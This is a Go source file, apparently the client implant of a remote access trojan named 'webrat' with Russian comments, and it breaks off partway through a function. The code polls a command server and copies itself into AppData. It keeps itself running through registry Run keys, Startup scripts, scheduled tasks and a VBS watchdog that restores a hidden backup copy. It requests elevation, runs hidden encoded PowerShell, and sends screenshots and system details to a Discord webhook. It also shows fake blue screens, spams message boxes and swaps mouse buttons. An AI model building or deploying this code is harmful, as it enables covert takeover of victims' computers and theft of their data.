package main

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha1"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"image/png"
	"io"
	"mime/multipart"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unicode/utf16"
	"unicode/utf8"
	"unsafe"
)

var (
	c2       = "http://127.0.0.1:3000"
	key      = "123"
	owner    = ""
	tag      = "default"
	build    = "dev"
	webhook  = ""
	admin    = "0"
	startup  = "0"
	run      = "0"
	schtask  = "0"
	taskName = "webrat"
	wd       = "0"
	wdName   = "webrat_wd"
	copyOn   = "0"
	copyDir  = "%APPDATA%"
	copyName = "webrat.exe"
	conn     = "0"
	newconn  = "0"
	shot     = "0"
	sys      = "0"
)

var httpc = &http.Client{
	Timeout: 30 * time.Second,
	Transport: &http.Transport{
		MaxIdleConns:        8,
		MaxIdleConnsPerHost: 8,
		DisableCompression:  true,
	},
}

type cmd struct {
	CID  string `json:"cid"`
	Type string `json:"type"`
	Arg  string `json:"arg"`
	Data string `json:"data"`
}

type pollResp struct {
	Commands []cmd `json:"commands"`
	Stream   bool  `json:"stream"`
	Scale    int   `json:"scale"`
	Error    string `json:"error"`
}

type inputEvt struct {
	Type string  `json:"type"`
	X    float64 `json:"x"`
	Y    float64 `json:"y"`
	Key  string  `json:"key"`
	Text string  `json:"text"`
}

type fileEnt struct {
	Name  string `json:"name"`
	Dir   bool   `json:"dir"`
	Size  int64  `json:"size"`
	Mtime int64  `json:"mtime"`
}

type msgOpts struct {
	Text    string `json:"text"`
	Title   string `json:"title"`
	Buttons string `json:"buttons"`
	Icon    string `json:"icon"`
}

var (
	idMu sync.RWMutex
	id   string
)

func getID() string {
	idMu.RLock()
	defer idMu.RUnlock()
	return id
}

func setID(v string) {
	idMu.Lock()
	id = v
	idMu.Unlock()
}

var (
	streamOn    atomic.Bool
	streamScale atomic.Int32
)

func base() string { return strings.TrimRight(c2, "/") }

func post(p string, body any) ([]byte, error) {
	var rd io.Reader
	if body != nil {
		b, err := json.Marshal(body)
		if err != nil {
			return nil, err
		}
		rd = bytes.NewReader(b)
	}
	req, err := http.NewRequest("POST", base()+p, rd)
	if err != nil {
		return nil, err
	}
	req.Header.Set("x-key", key)
	req.Header.Set("content-type", "application/json")
	res, err := httpc.Do(req)
	if err != nil {
		return nil, err
	}
	defer res.Body.Close()
	return io.ReadAll(res.Body)
}

func postRaw(p string, data []byte, hdr map[string]string) error {
	req, err := http.NewRequest("POST", base()+p, bytes.NewReader(data))
	if err != nil {
		return err
	}
	req.Header.Set("x-key", key)
	req.Header.Set("content-type", "application/octet-stream")
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	res, err := httpc.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, res.Body)
	res.Body.Close()
	return nil
}

// ---- winapi ----

var (
	user32   = syscall.NewLazyDLL("user32.dll")
	gdi32    = syscall.NewLazyDLL("gdi32.dll")
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	shell32  = syscall.NewLazyDLL("shell32.dll")

	procCreateMutexW          = kernel32.NewProc("CreateMutexW")
	procSetProcessDPIAware    = user32.NewProc("SetProcessDPIAware")
	procGetDC                 = user32.NewProc("GetDC")
	procReleaseDC             = user32.NewProc("ReleaseDC")
	procGetSystemMetrics      = user32.NewProc("GetSystemMetrics")
	procSetCursorPos          = user32.NewProc("SetCursorPos")
	procMouseEvent            = user32.NewProc("mouse_event")
	procKeybdEvent            = user32.NewProc("keybd_event")
	procVkKeyScanW            = user32.NewProc("VkKeyScanW")
	procMessageBoxW           = user32.NewProc("MessageBoxW")
	procGetIconInfo           = user32.NewProc("GetIconInfo")
	procDrawIconEx            = user32.NewProc("DrawIconEx")
	procDestroyIcon           = user32.NewProc("DestroyIcon")
	procSystemParametersInfoW = user32.NewProc("SystemParametersInfoW")
	procSendMessageW          = user32.NewProc("SendMessageW")
	procSwapMouseButton       = user32.NewProc("SwapMouseButton")

	procIsUserAnAdmin = shell32.NewProc("IsUserAnAdmin")
	procShellExecuteW = shell32.NewProc("ShellExecuteW")
	procExtractIconEx = shell32.NewProc("ExtractIconExW")

	procCreateCompatibleDC     = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap = gdi32.NewProc("CreateCompatibleBitmap")
	procCreateDIBSection       = gdi32.NewProc("CreateDIBSection")
	procSelectObject           = gdi32.NewProc("SelectObject")
	procStretchBlt             = gdi32.NewProc("StretchBlt")
	procSetStretchBltMode      = gdi32.NewProc("SetStretchBltMode")
	procSetBrushOrgEx          = gdi32.NewProc("SetBrushOrgEx")
	procGetDIBits              = gdi32.NewProc("GetDIBits")
	procDeleteObject           = gdi32.NewProc("DeleteObject")
	procDeleteDC               = gdi32.NewProc("DeleteDC")

	procCreateToolhelp32Snapshot   = kernel32.NewProc("CreateToolhelp32Snapshot")
	procProcess32FirstW            = kernel32.NewProc("Process32FirstW")
	procProcess32NextW             = kernel32.NewProc("Process32NextW")
	procOpenProcess                = kernel32.NewProc("OpenProcess")
	procCloseHandle                = kernel32.NewProc("CloseHandle")
	procQueryFullProcessImageNameW = kernel32.NewProc("QueryFullProcessImageNameW")
	procTerminateProcess           = kernel32.NewProc("TerminateProcess")
	procGetCurrentProcessID        = kernel32.NewProc("GetCurrentProcessId")
	procGlobalMemoryStatusEx       = kernel32.NewProc("GlobalMemoryStatusEx")
	procGetTickCount64             = kernel32.NewProc("GetTickCount64")
)

// ---- права администратора ----

func isAdmin() bool {
	r, _, _ := procIsUserAnAdmin.Call()
	return r != 0
}

func relaunchElevated() bool {
	exe, err := os.Executable()
	if err != nil {
		return false
	}
	verb, _ := syscall.UTF16PtrFromString("runas")
	file, _ := syscall.UTF16PtrFromString(exe)
	arg, _ := syscall.UTF16PtrFromString("-elev")
	dir, _ := syscall.UTF16PtrFromString(filepath.Dir(exe))
	r, _, _ := procShellExecuteW.Call(0,
		uintptr(unsafe.Pointer(verb)),
		uintptr(unsafe.Pointer(file)),
		uintptr(unsafe.Pointer(arg)),
		uintptr(unsafe.Pointer(dir)),
		1)
	return r > 32
}

func msgBox(title, text string) {
	t, _ := syscall.UTF16PtrFromString(text)
	c, _ := syscall.UTF16PtrFromString(title)
	procMessageBoxW.Call(0, uintptr(unsafe.Pointer(t)), uintptr(unsafe.Pointer(c)), 0x10|0x40000)
}

// ---- пути и копирование ----

var envRe = regexp.MustCompile(`%([^%]+)%`)

func getenv(name string) string {
	if v, ok := os.LookupEnv(name); ok && v != "" {
		return v
	}
	for _, k := range []string{"TEMP", "TMP", "APPDATA", "LOCALAPPDATA", "USERPROFILE", "SystemDrive", "SystemRoot", "ProgramFiles"} {
		if strings.EqualFold(k, name) {
			if v, ok := os.LookupEnv(k); ok {
				return v
			}
		}
	}
	return ""
}

// expand раскрывает %VAR% (os.ExpandEnv умеет только $VAR и оставлял "%APPDATA%" как есть)
func expand(s string) string {
	out := envRe.ReplaceAllStringFunc(s, func(m string) string {
		if v := getenv(strings.Trim(m, "%")); v != "" {
			return v
		}
		return m
	})
	return os.Expand(out, getenv)
}

func baseDir() string {
	for _, k := range []string{"LOCALAPPDATA", "APPDATA", "USERPROFILE"} {
		if v := os.Getenv(k); v != "" {
			return v
		}
	}
	return os.TempDir()
}

// absDir делает путь абсолютным, иначе он резолвится от cwd (System32 у планировщика)
func absDir(dir string) string {
	dir = strings.TrimSpace(dir)
	if dir == "" {
		return ""
	}
	if !filepath.IsAbs(dir) {
		dir = filepath.Join(baseDir(), dir)
	}
	return filepath.Clean(dir)
}

func destPath() string {
	dir := absDir(expand(copyDir))
	if dir == "" || strings.Contains(dir, "%") {
		dir = filepath.Join(baseDir(), "webrat")
	}
	name := strings.TrimSpace(copyName)
	if name == "" {
		name = "webrat.exe"
	}
	if !strings.HasSuffix(strings.ToLower(name), ".exe") {
		name += ".exe"
	}
	name = strings.Map(func(r rune) rune {
		if strings.ContainsRune(`\/:*?"<>|`, r) {
			return '_'
		}
		return r
	}, name)
	return filepath.Join(dir, name)
}

func targetPath() string {
	if copyOn == "1" {
		if p := destPath(); p != "" {
			return p
		}
	}
	return filepath.Join(baseDir(), "webrat", "webrat.exe")
}

func copySelf(dst string) bool {
	self, err := os.Executable()
	if err != nil {
		return false
	}
	if strings.EqualFold(filepath.Clean(self), filepath.Clean(dst)) {
		return false
	}
	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		return false
	}
	src, err := os.Open(self)
	if err != nil {
		return false
	}
	defer src.Close()
	out, err := os.Create(dst)
	if err != nil {
		return false
	}
	_, cerr := io.Copy(out, src)
	out.Close()
	if cerr != nil {
		return false
	}
	st, err := os.Stat(dst)
	if err != nil || st.Size() == 0 {
		return false
	}
	return true
}

func selfCopy() bool {
	if copyOn != "1" {
		return false
	}
	dst := destPath()
	if dst == "" || !copySelf(dst) {
		return false
	}
	c := exec.Command(dst)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := c.Start(); err != nil {
		return false
	}
	return true
}

// ---- автозапуск, задачи, удаление ----

func wscriptPath() string {
	if sr := os.Getenv("SystemRoot"); sr != "" {
		return filepath.Join(sr, "System32", "wscript.exe")
	}
	return "wscript.exe"
}

func addTask(name, target string, everyMinute bool) bool {
	cmd := `"` + target + `"`
	if strings.EqualFold(filepath.Ext(target), ".vbs") {
		cmd = `"` + wscriptPath() + `" //B "` + target + `"`
	}
	args := []string{"/create", "/tn", name, "/tr", cmd, "/f"}
	if everyMinute {
		args = append(args, "/sc", "minute", "/mo", "1")
	} else {
		args = append(args, "/sc", "onlogon")
	}
	if admin == "1" {
		args = append(args, "/rl", "highest")
	}
	c := exec.Command("schtasks", args...)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c.Run() == nil
}

func startupFile() string {
	return filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "webrat.cmd")
}

func wdStartupPath() string {
	return filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "webrat_wd.cmd")
}

func wdStartup(vbs string) {
	body := "@echo off\r\nstart \"\" /min \"" + wscriptPath() + "\" //B \"" + vbs + "\"\r\n"
	os.WriteFile(wdStartupPath(), []byte(body), 0o644)
}

// wdScript — сторож: возвращает удалённый файл из скрытой копии wdt.dat,
// поднимает процесс и заново ставит автозапуск, если его снесли.
func wdScript(target string) string {
	dir := filepath.Dir(target)
	p := filepath.Join(dir, "wdt.vbs")
	exe := filepath.Base(target)
	lines := []string{
		`' webrat watchdog`,
		`On Error Resume Next`,
		`Dim fso, sh, d, exe, bak, alive, p, q, ws, tr, rl, cmd`,
		`Set fso = CreateObject("Scripting.FileSystemObject")`,
		`Set sh = CreateObject("WScript.Shell")`,
		`d = fso.GetParentFolderName(WScript.ScriptFullName)`,
		`exe = d & "\` + exe + `"`,
		`bak = d & "\wdt.dat"`,
		`q = Chr(34)`,
		`ws = sh.ExpandEnvironmentStrings("%SystemRoot%\System32\wscript.exe")`,
		`rl = ""`,
	}
	if admin == "1" {
		lines = append(lines, `rl = " /rl highest"`)
	}
	lines = append(lines,
		`If Not fso.FileExists(exe) Then`,
		`  If fso.FileExists(bak) Then fso.CopyFile bak, exe, True`,
		`End If`,
		`If Not fso.FileExists(exe) Then WScript.Quit`,
	)
	if run == "1" {
		lines = append(lines,
			`v = sh.RegRead("HKCU\Software\Microsoft\Windows\CurrentVersion\Run\webrat")`,
			`If Err.Number <> 0 Or v = "" Then`,
			`  Err.Clear`,
			`  sh.Run "reg add " & q & "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" & q & " /v webrat /t REG_SZ /d " & q & exe & q & " /f", 0, True`,
			`End If`,
			`Err.Clear`,
		)
	}
	if startup == "1" {
		lines = append(lines,
			`st = sh.ExpandEnvironmentStrings("%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\webrat.cmd")`,
			`If Not fso.FileExists(st) Then`,
			`  Set f = fso.CreateTextFile(st, True)`,
			`  f.WriteLine "@echo off"`,
			`  f.WriteLine "start " & q & q & " /min " & q & exe & q`,
			`  f.Close`,
			`End If`,
		)
	}
	if schtask == "1" {
		lines = append(lines,
			`If sh.Run("schtasks /query /tn " & q & `+qtask()+` & q, 0, True) <> 0 Then`,
			`  cmd = "schtasks /create /tn " & q & `+qtask()+` & q & " /tr " & q & exe & q & " /sc onlogon /f" & rl`,
			`  sh.Run cmd, 0, True`,
			`End If`,
		)
	}
	lines = append(lines,
		`If sh.Run("schtasks /query /tn " & q & `+qwd()+` & q, 0, True) <> 0 Then`,
		`  tr = q & ws & q & " //B " & q & WScript.ScriptFullName & q`,
		`  cmd = "schtasks /create /tn " & q & `+qwd()+` & q & " /tr " & tr & " /sc minute /mo 1 /f" & rl`,
		`  sh.Run cmd, 0, True`,
		`End If`,
		`alive = False`,
		`For Each p In GetObject("winmgmts:\\.\root\cimv2").ExecQuery("Select ProcessId From Win32_Process Where Name='`+exe+`'")`,
		`  alive = True`,
		`Next`,
		`If Not alive Then sh.Run q & exe & q, 0, False`,
		``,
	)
	os.WriteFile(p, []byte(strings.Join(lines, "\r\n")), 0o644)
	return p
}

func qtask() string {
	if strings.TrimSpace(taskName) == "" {
		return "webrat"
	}
	return strings.TrimSpace(taskName)
}

func qwd() string {
	if strings.TrimSpace(wdName) == "" {
		return "webrat_wd"
	}
	return strings.TrimSpace(wdName)
}

func install() {
	self, _ := os.Executable()
	target := targetPath()
	if !copySelf(target) {
		if st, err := os.Stat(target); err != nil || st.Size() == 0 {
			target = self
		}
	}

	if startup == "1" {
		os.WriteFile(startupFile(), []byte("@echo off\r\nstart \"\" /min \""+target+"\"\r\n"), 0o644)
	}
	if run == "1" {
		exec.Command("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
			"/v", "webrat", "/t", "REG_SZ", "/d", target, "/f").Run()
	}
	if schtask == "1" {
		addTask(qtask(), target, false)
	}
	if wd == "1" {
		bak := filepath.Join(filepath.Dir(target), "wdt.dat")
		if b, err := os.ReadFile(target); err == nil {
			if os.WriteFile(bak, b, 0o644) == nil {
				exec.Command("attrib", "+h", bak).Run()
			}
		}
		vbs := wdScript(target)
		if !addTask(qwd(), vbs, true) {
			wdStartup(vbs)
		}
	}
}

// ---- сторож автозапуска: возвращает снесённые ключ, задачи и файлы ----

func exists(p string) bool {
	_, err := os.Stat(p)
	return err == nil
}

func sizeOf(p string) int64 {
	st, err := os.Stat(p)
	if err != nil {
		return 0
	}
	return st.Size()
}

func taskExists(name string) bool {
	if strings.TrimSpace(name) == "" {
		return true
	}
	c := exec.Command("schtasks", "/query", "/tn", name)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c.Run() == nil
}

func runKeyExists() bool {
	c := exec.Command("reg", "query", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "webrat")
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c.Run() == nil
}

func guardOnce() {
	if startup != "1" && run != "1" && schtask != "1" && wd != "1" {
		return
	}
	self, _ := os.Executable()
	target := targetPath()
	if sizeOf(target) == 0 {
		if !copySelf(target) && sizeOf(target) == 0 {
			target = self
		}
	}

	if startup == "1" && !exists(startupFile()) {
		os.WriteFile(startupFile(), []byte("@echo off\r\nstart \"\" /min \""+target+"\"\r\n"), 0o644)
	}
	if run == "1" && !runKeyExists() {
		exec.Command("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
			"/v", "webrat", "/t", "REG_SZ", "/d", target, "/f").Run()
	}
	if schtask == "1" && !taskExists(taskName) {
		addTask(qtask(), target, false)
	}
	if wd == "1" {
		dir := filepath.Dir(target)
		bak := filepath.Join(dir, "wdt.dat")
		vbs := filepath.Join(dir, "wdt.vbs")
		if !exists(bak) && exists(target) {
			if b, err := os.ReadFile(target); err == nil {
				if os.WriteFile(bak, b, 0o644) == nil {
					exec.Command("attrib", "+h", bak).Run()
				}
			}
		}
		if !exists(vbs) {
			wdScript(target)
		}
		if !taskExists(wdName) {
			if !addTask(qwd(), vbs, true) {
				wdStartup(vbs)
			}
		}
	}
}

func guardLoop() {
	for {
		time.Sleep(45 * time.Second)
		guardOnce()
	}
}

func uninstall() error {
	exec.Command("reg", "delete", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "/v", "webrat", "/f").Run()
	os.Remove(startupFile())
	os.Remove(wdStartupPath())
	if taskName != "" {
		exec.Command("schtasks", "/delete", "/tn", taskName, "/f").Run()
	}
	if wdName != "" {
		exec.Command("schtasks", "/delete", "/tn", wdName, "/f").Run()
	}

	self, err := os.Executable()
	if err != nil {
		return err
	}
	dir := filepath.Dir(self)
	script := filepath.Join(os.TempDir(), "wr_un_"+strconv.FormatInt(time.Now().UnixNano(), 36)+".cmd")
	body := "@echo off\r\ntimeout /t 2 /nobreak >nul\r\n" +
		`del /f /q "` + self + `" 2>nul` + "\r\n" +
		`del /f /q "` + filepath.Join(dir, "wdt.vbs") + `" 2>nul` + "\r\n" +
		`del /f /q "` + filepath.Join(dir, "wdt.dat") + `" 2>nul` + "\r\n" +
		`del /f /q "` + filepath.Join(dir, "wdt.cmd") + `" 2>nul` + "\r\n" +
		`rd /q "` + dir + `" 2>nul` + "\r\n" +
		`del /f /q "%~f0" 2>nul` + "\r\n"
	os.WriteFile(script, []byte(body), 0o644)
	c := exec.Command("cmd", "/c", script)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c.Start()
}

// ---- fun ----

func psQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func psEncoded(script string) *exec.Cmd {
	u := utf16.Encode([]rune(script))
	b := make([]byte, len(u)*2)
	for i, r := range u {
		b[i*2] = byte(r)
		b[i*2+1] = byte(r >> 8)
	}
	enc := base64.StdEncoding.EncodeToString(b)
	c := exec.Command("powershell", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", enc)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c
}

func openURL(u string) error {
	u = strings.TrimSpace(u)
	if u == "" {
		return fmt.Errorf("пустая ссылка")
	}
	if !strings.Contains(u, "://") {
		u = "https://" + u
	}
	verb, _ := syscall.UTF16PtrFromString("open")
	file, _ := syscall.UTF16PtrFromString(u)
	r, _, _ := procShellExecuteW.Call(0, uintptr(unsafe.Pointer(verb)), uintptr(unsafe.Pointer(file)), 0, 0, 1)
	if r <= 32 {
		return fmt.Errorf("не удалось открыть ссылку")
	}
	return nil
}

func setWall(data string) (string, error) {
	b, err := base64.StdEncoding.DecodeString(data)
	if err != nil || len(b) < 8 {
		return "", fmt.Errorf("картинка не получена")
	}
	if len(b) > 12*1024*1024 {
		return "", fmt.Errorf("картинка больше 12 мб")
	}
	dir := filepath.Join(os.Getenv("APPDATA"), "webrat")
	os.MkdirAll(dir, 0o755)
	ext := ".jpg"
	if bytes.HasPrefix(b, []byte("\x89PNG")) {
		ext = ".png"
	}
	p := filepath.Join(dir, "wall"+ext)
	if err := os.WriteFile(p, b, 0o644); err != nil {
		return "", err
	}
	exec.Command("reg", "add", `HKCU\Control Panel\Desktop`, "/v", "WallpaperStyle", "/t", "REG_SZ", "/d", "10", "/f").Run()
	exec.Command("reg", "add", `HKCU\Control Panel\Desktop`, "/v", "TileWallpaper", "/t", "REG_SZ", "/d", "0", "/f").Run()
	ptr, _ := syscall.UTF16PtrFromString(p)
	ok, _, _ := procSystemParametersInfoW.Call(0x0014, 0, uintptr(unsafe.Pointer(ptr)), 0x01|0x02)
	if ok == 0 {
		return "", fmt.Errorf("система не приняла обои")
	}
	return "обои заменены", nil
}

var msgBtn = map[string]uintptr{
	"ok": 0x0, "okcancel": 0x1, "yesno": 0x4, "yesnocancel": 0x3, "retrycancel": 0x5,
}

var msgIco = map[string]uintptr{
	"error": 0x10, "question": 0x20, "warn": 0x30, "info": 0x40,
}

var msgRes = map[uintptr]string{
	1: "ok", 2: "cancel", 6: "да", 7: "нет", 10: "повтор", 11: "продолжить",
}

func showMsg(o msgOpts) (string, error) {
	text := strings.TrimSpace(o.Text)
	if text == "" {
		return "", fmt.Errorf("пустой текст")
	}
	if len(text) > 2000 {
		text = text[:2000]
	}
	title := strings.TrimSpace(o.Title)
	if title == "" {
		title = "webrat"
	}
	flags := msgBtn[o.Buttons] | msgIco[o.Icon] | 0x4000 | 0x40000
	t, _ := syscall.UTF16PtrFromString(text)
	cp, _ := syscall.UTF16PtrFromString(title)
	r, _, _ := procMessageBoxW.Call(0, uintptr(unsafe.Pointer(t)), uintptr(unsafe.Pointer(cp)), flags)
	if s, ok := msgRes[r]; ok {
		return s, nil
	}
	return fmt.Sprintf("код %d", r), nil
}

func spamMsg(o msgOpts, count, delay int) string {
	if count < 1 {
		count = 1
	}
	if count > 200 {
		count = 200
	}
	if delay < 0 {
		delay = 0
	}
	go func() {
		for i := 0; i < count; i++ {
			showMsg(o)
			if delay > 0 {
				time.Sleep(time.Duration(delay) * time.Millisecond)
			}
		}
	}()
	return fmt.Sprintf("запущено %d окон", count)
}

func speak(text string) (string, error) {
	text = strings.TrimSpace(text)
	if text == "" {
		return "", fmt.Errorf("пустой текст")
	}
	if len(text) > 1500 {
		text = text[:1500]
	}
	script := "Add-Type -AssemblyName System.Speech\r\n" +
		"$s = New-Object System.Speech.Synthesis.SpeechSynthesizer\r\n" +
		"$s.Speak(" + psQuote(text) + ")"
	go psEncoded(script).Run()
	return "говорю", nil
}

func bsodScript() string {
	return strings.Join([]string{
		"Add-Type -AssemblyName System.Windows.Forms",
		"Add-Type -AssemblyName System.Drawing",
		"$f = New-Object Windows.Forms.Form",
		"$f.FormBorderStyle = 'None'",
		"$f.WindowState = 'Maximized'",
		"$f.TopMost = $true",
		"$f.KeyPreview = $true",
		"$f.BackColor = [Drawing.Color]::FromArgb(0,120,215)",
		"$big = New-Object Windows.Forms.Label",
		"$big.Text = ':('",
		"$big.Font = New-Object Drawing.Font('Segoe UI', 90)",
		"$big.ForeColor = [Drawing.Color]::White",
		"$big.AutoSize = $true",
		"$big.Location = New-Object Drawing.Point(90, 110)",
		"$f.Controls.Add($big)",
		"$t = New-Object Windows.Forms.Label",
		"$t.Text = \"На вашем ПК возникла проблема, и его необходимо перезагрузить.`nКод ошибки: CRITICAL_PROCESS_DIED`n`n0% завершено\"",
		"$t.Font = New-Object Drawing.Font('Segoe UI', 20)",
		"$t.ForeColor = [Drawing.Color]::White",
		"$t.AutoSize = $true",
		"$t.Location = New-Object Drawing.Point(100, 320)",
		"$f.Controls.Add($t)",
		"$f.Add_KeyDown({ $f.Close() })",
		"$f.Add_Click({ $f.Close() })",
		"$f.ShowDialog()",
	}, "\r\n")
}

func volume(dir string, count int) string {
	if count < 1 {
		count = 5
	}
	if count > 60 {
		count = 60
	}
	if dir == "mute" {
		procKeybdEvent.Call(0xAD, 0, 0, 0)
		procKeybdEvent.Call(0xAD, 0, 2, 0)
		return "звук переключён"
	}
	code := uintptr(0xAF)
	label := "громче"
	if dir == "down" {
		code = 0xAE
		label = "тише"
	}
	for i := 0; i < count; i++ {
		procKeybdEvent.Call(code, 0, 0, 0)
		procKeybdEvent.Call(code, 0, 2, 0)
		time.Sleep(30 * time.Millisecond)
	}
	return fmt.Sprintf("%s на %d", label, count)
}

func setClip(text string) (string, error) {
	if strings.TrimSpace(text) == "" {
		return "", fmt.Errorf("пустой текст")
	}
	if len(text) > 20000 {
		text = text[:20000]
	}
	out, err := psEncoded("Set-Clipboard -Value " + psQuote(text)).CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("%s", strings.TrimSpace(decodeOut(out)))
	}
	return "скопировано", nil
}

func swapButtons() string {
	cur, _, _ := procGetSystemMetrics.Call(23)
	if cur != 0 {
		procSwapMouseButton.Call(0)
		return "кнопки как обычно"
	}
	procSwapMouseButton.Call(1)
	return "кнопки мыши поменяны"
}

func toggleIcons() (string, error) {
	out, _ := exec.Command("reg", "query",
		`HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced`, "/v", "HideIcons").Output()
	hidden := strings.Contains(strings.ToLower(string(out)), "0x1")
	val := "1"
	if hidden {
		val = "0"
	}
	c := exec.Command("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced`,
		"/v", "HideIcons", "/t", "REG_DWORD", "/d", val, "/f")
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := c.Run(); err != nil {
		return "", err
	}
	exec.Command("ie4uinit.exe", "-show").Run()
	if hidden {
		return "иконки показаны", nil
	}
	return "иконки скрыты", nil
}

// ---- discord webhook ----

type hookField struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Inline bool   `json:"inline"`
}

func isFirstRun() bool {
	p := filepath.Join(os.Getenv("APPDATA"), "webrat", "seen")
	if _, err := os.Stat(p); err == nil {
		return false
	}
	os.MkdirAll(filepath.Dir(p), 0o755)
	os.WriteFile(p, []byte("1"), 0o644)
	return true
}

func baseFields(ip string) []hookField {
	host, _ := os.Hostname()
	return []hookField{
		{Name: "host", Value: host, Inline: true},
		{Name: "user", Value: os.Getenv("USERNAME"), Inline: true},
		{Name: "ip", Value: ip, Inline: true},
		{Name: "os", Value: "windows " + os.Getenv("PROCESSOR_ARCHITECTURE"), Inline: true},
		{Name: "tag", Value: tag, Inline: true},
		{Name: "build", Value: build, Inline: true},
	}
}

func notify(kind, ip string) {
	title := "connect"
	color := 0x2ecc71
	if kind == "new" {
		title = "new connect"
		color = 0x4da3ff
	}
	if ip == "" {
		ip = "—"
	}
	send(map[string]any{
		"username": "webrat",
		"embeds": []any{map[string]any{
			"title":     title,
			"color":     color,
			"fields":    baseFields(ip),
			"footer":    map[string]string{"text": "webrat panel"},
			"timestamp": time.Now().UTC().Format(time.RFC3339),
		}},
	}, nil)
}

func sendShot(ip string) {
	b, err := grab(2)
	if err != nil || len(b) == 0 {
		return
	}
	if ip == "" {
		ip = "—"
	}
	send(map[string]any{
		"username": "webrat",
		"embeds": []any{map[string]any{
			"title":     "screenshot",
			"color":     0x9b59b6,
			"image":     map[string]string{"url": "attachment://screen.jpg"},
			"fields":    baseFields(ip),
			"footer":    map[string]string{"text": "webrat panel"},
			"timestamp": time.Now().UTC().Format(time.RFC3339),
		}},
	}, b)
}

func regValue(key, name string) string {
	out, err := exec.Command("reg", "query", key, "/v", name).Output()
	if err != nil {
		return ""
	}
	for _, line := range strings.Split(string(out), "\n") {
		i := strings.Index(line, "REG_SZ")
		if i < 0 {
			continue
		}
		return strings.TrimSpace(line[i+6:])
	}
	return ""
}

type memStatusEx struct {
	Length               uint32
	MemoryLoad           uint32
	TotalPhys            uint64
	AvailPhys            uint64
	TotalPageFile        uint64
	AvailPageFile        uint64
	TotalVirtual         uint64
	AvailVirtual         uint64
	AvailExtendedVirtual uint64
}

func gb(n uint64) string {
	return fmt.Sprintf("%.1f гб", float64(n)/1073741824)
}

func sendSys(ip string) {
	key := `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion`
	osName := regValue(key, "ProductName")
	ver := regValue(key, "DisplayVersion")
	buildNo := regValue(key, "CurrentBuild")
	cpu := regValue(`HKLM\HARDWARE\DESCRIPTION\System\CentralProcessor\0`, "ProcessorNameString")

	var ms memStatusEx
	ms.Length = uint32(unsafe.Sizeof(ms))
	procGlobalMemoryStatusEx.Call(uintptr(unsafe.Pointer(&ms)))

	up, _, _ := procGetTickCount64.Call()
	upd := time.Duration(up) * time.Millisecond
	uptime := fmt.Sprintf("%dд %dч %dм", int(upd.Hours())/24, int(upd.Hours())%24, int(upd.Minutes())%60)

	if ip == "" {
		ip = "—"
	}
	host, _ := os.Hostname()
	osFull := strings.TrimSpace(osName + " " + ver + " (" + buildNo + ")")
	send(map[string]any{
		"username": "webrat",
		"embeds": []any{map[string]any{
			"title": "system info",
			"color": 0xf1c40f,
			"fields": []hookField{
				{Name: "host", Value: host, Inline: true},
				{Name: "user", Value: os.Getenv("USERNAME"), Inline: true},
				{Name: "ip", Value: ip, Inline: true},
				{Name: "os", Value: firstNonEmpty(osFull, "—"), Inline: false},
				{Name: "cpu", Value: firstNonEmpty(strings.TrimSpace(cpu), "—"), Inline: false},
				{Name: "ram", Value: gb(ms.TotalPhys-ms.AvailPhys) + " / " + gb(ms.TotalPhys), Inline: true},
				{Name: "uptime", Value: uptime, Inline: true},
			},
			"footer":    map[string]string{"text": "webrat panel"},
			"timestamp": time.Now().UTC().Format(time.RFC3339),
		}},
	}, nil)
}

func firstNonEmpty(a, b string) string {
	if strings.TrimSpace(a) == "" {
		return b
	}
	return a
}

func send(payload map[string]any, file []byte) {
	if webhook == "" {
		return
	}
	raw, err := json.Marshal(payload)
	if err != nil {
		return
	}
	var body bytes.Buffer
	ctype := "application/json"
	if file == nil {
		body.Write(raw)
	} else {
		w := multipart.NewWriter(&body)
		if w.WriteField("payload_json", string(raw)) != nil {
			return
		}
		part, err := w.CreateFormFile("files[0]", "screen.jpg")
		if err != nil {
			return
		}
		part.Write(file)
		w.Close()
		ctype = w.FormDataContentType()
	}
	req, err := http.NewRequest("POST", webhook, &body)
	if err != nil {
		return
	}
	req.Header.Set("content-type", ctype)
	res, err := httpc.Do(req)
	if err != nil {
		return
	}
	io.Copy(io.Discard, res.Body)
	res.Body.Close()
}

func announce(ip string) {
	if webhook == "" {
		return
	}
	if newconn == "1" && isFirstRun() {
		notify("new", ip)
		time.Sleep(900 * time.Millisecond)
	}
	if conn == "1" {
		notify("connect", ip)
		time.Sleep(900 * time.Millisecond)
	}
	if shot == "1" {
		sendShot(ip)
